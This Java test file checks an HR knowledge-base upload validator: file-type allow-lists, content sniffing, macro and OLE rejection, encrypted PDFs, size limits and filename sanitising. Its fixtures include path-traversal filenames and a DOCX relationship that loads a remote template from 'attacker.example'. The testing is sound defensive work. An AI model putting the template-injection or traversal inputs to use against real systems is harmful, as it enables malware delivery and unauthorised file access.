package com.peoplemind.ai.knowledge;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;
import java.util.zip.ZipOutputStream;
import org.apache.pdfbox.pdmodel.PDDocument;
import org.apache.pdfbox.pdmodel.PDPage;
import org.apache.pdfbox.pdmodel.encryption.AccessPermission;
import org.apache.pdfbox.pdmodel.encryption.StandardProtectionPolicy;
import org.junit.jupiter.api.Test;

/** upload validation: allow-list, content sniffing, macros, encryption, limits, filenames. */
class UploadValidatorTest {

    private static final Path APEX = Path.of("../data/seed/knowledge/apex");
    private final UploadValidator validator = new UploadValidator(KnowledgeTestLimits.STORAGE);

    static byte[] seed(String name) throws Exception {
        return Files.readAllBytes(APEX.resolve(name));
    }

    static String code(Throwable t) {
        return ((DocumentRejectedException) t).errorCode();
    }

    @Test
    void acceptsAllowedTypesAndSanitisesFilename() throws Exception {
        var v = validator.validate("../../etc/handbook.pdf", seed("employee-handbook.pdf"));
        assertThat(v.type()).isEqualTo(DocType.PDF);
        assertThat(v.safeFilename()).isEqualTo("handbook.pdf");
        assertThat(v.sha256()).hasSize(64);
        assertThat(validator.validate("C:\\temp\\x.docx", seed("sick-leave-policy.docx")).safeFilename())
                .isEqualTo("x.docx");
        assertThat(validator.validate("notes.md", "# Title\n\nBody".getBytes(StandardCharsets.UTF_8)).type())
                .isEqualTo(DocType.MARKDOWN);
    }

    @Test
    void rejectsUnsupportedExtensionsIncludingMacroEnabledWord() {
        assertThatThrownBy(() -> validator.validate("evil.docm", seed("sick-leave-policy.docx")))
                .satisfies(e -> assertThat(code(e)).isEqualTo("UNSUPPORTED_FILE_TYPE"));
        assertThatThrownBy(() -> validator.validate("run.exe", new byte[] {1, 2, 3}))
                .satisfies(e -> assertThat(code(e)).isEqualTo("UNSUPPORTED_FILE_TYPE"));
        assertThatThrownBy(() -> validator.validate("page.html", "<html></html>".getBytes(StandardCharsets.UTF_8)))
                .satisfies(e -> assertThat(code(e)).isEqualTo("UNSUPPORTED_FILE_TYPE"));
    }

    @Test
    void rejectsContentThatDoesNotMatchTheExtension() throws Exception {
        assertThatThrownBy(() -> validator.validate("fake.txt", seed("employee-handbook.pdf")))
                .satisfies(e -> assertThat(code(e)).isEqualTo("FILE_TYPE_MISMATCH"));
        assertThatThrownBy(() -> validator.validate("fake.pdf", "just text".getBytes(StandardCharsets.UTF_8)))
                .satisfies(e -> assertThat(code(e)).isEqualTo("FILE_TYPE_MISMATCH"));
        assertThatThrownBy(() -> validator.validate("fake.docx", seed("employee-handbook.pdf")))
                .satisfies(e -> assertThat(code(e)).isEqualTo("FILE_TYPE_MISMATCH"));
    }

    @Test
    void rejectsDocxWithMacroProjectOrEmbeddedObjects() throws Exception {
        byte[] withMacro = addEntry(seed("sick-leave-policy.docx"), "word/vbaProject.bin", new byte[] {0, 1, 2});
        assertThatThrownBy(() -> validator.validate("policy.docx", withMacro))
                .satisfies(e -> assertThat(code(e)).isEqualTo("MACRO_NOT_ALLOWED"));
        byte[] withOle = addEntry(seed("sick-leave-policy.docx"), "word/embeddings/oleObject1.bin", new byte[] {9});
        assertThatThrownBy(() -> validator.validate("policy.docx", withOle))
                .satisfies(e -> assertThat(code(e)).isEqualTo("MACRO_NOT_ALLOWED"));
    }

    @Test
    void rejectsDocxLoadingExternalResources() throws Exception {
        String rels = "<?xml version=\"1.0\"?><Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">"
                + "<Relationship Id=\"rId99\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\""
                + " Target=\"http://attacker.example/t.dotm\" TargetMode=\"External\"/></Relationships>";
        byte[] doc = addEntry(seed("sick-leave-policy.docx"), "word/_rels/settings.xml.rels",
                rels.getBytes(StandardCharsets.UTF_8));
        assertThatThrownBy(() -> validator.validate("policy.docx", doc))
                .satisfies(e -> assertThat(code(e)).isEqualTo("EXTERNAL_RESOURCE_NOT_ALLOWED"));
    }

    @Test
    void rejectsEncryptedPdf() throws Exception {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        try (PDDocument d = new PDDocument()) {
            d.addPage(new PDPage());
            StandardProtectionPolicy p = new StandardProtectionPolicy("owner-pw", "user-pw", new AccessPermission());
            p.setEncryptionKeyLength(128);
            d.protect(p);
            d.save(out);
        }
        assertThatThrownBy(() -> validator.validate("secret.pdf", out.toByteArray()))
                .satisfies(e -> assertThat(code(e)).isEqualTo("ENCRYPTED_FILE"));
    }

    @Test
    void rejectsEmptyOversizedAndBadlyEncodedFiles() {
        assertThatThrownBy(() -> validator.validate("a.txt", new byte[0]))
                .satisfies(e -> assertThat(code(e)).isEqualTo("FILE_EMPTY"));
        assertThatThrownBy(() -> validator.validate("a.txt", new byte[10_485_761]))
                .satisfies(e -> assertThat(code(e)).isEqualTo("FILE_TOO_LARGE"));
        assertThatThrownBy(() -> validator.validate("a.txt", new byte[] {'a', (byte) 0xC3, (byte) 0x28, 'b'}))
                .satisfies(e -> assertThat(code(e)).isIn("INVALID_ENCODING", "FILE_TYPE_MISMATCH"));
        assertThatThrownBy(() -> validator.validate("..", "x".getBytes(StandardCharsets.UTF_8)))
                .satisfies(e -> assertThat(code(e)).isIn("INVALID_FILENAME", "UNSUPPORTED_FILE_TYPE"));
    }

    /** Copies a DOCX and appends one ZIP entry (macro / OLE / relationship injection fixtures). */
    static byte[] addEntry(byte[] docx, String name, byte[] content) throws Exception {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        try (ZipInputStream in = new ZipInputStream(new ByteArrayInputStream(docx));
                ZipOutputStream zip = new ZipOutputStream(out)) {
            ZipEntry e;
            while ((e = in.getNextEntry()) != null) {
                if (e.getName().equals(name)) {
                    continue;
                }
                zip.putNextEntry(new ZipEntry(e.getName()));
                in.transferTo(zip);
                zip.closeEntry();
            }
            zip.putNextEntry(new ZipEntry(name));
            zip.write(content);
            zip.closeEntry();
        }
        return out.toByteArray();
    }
}
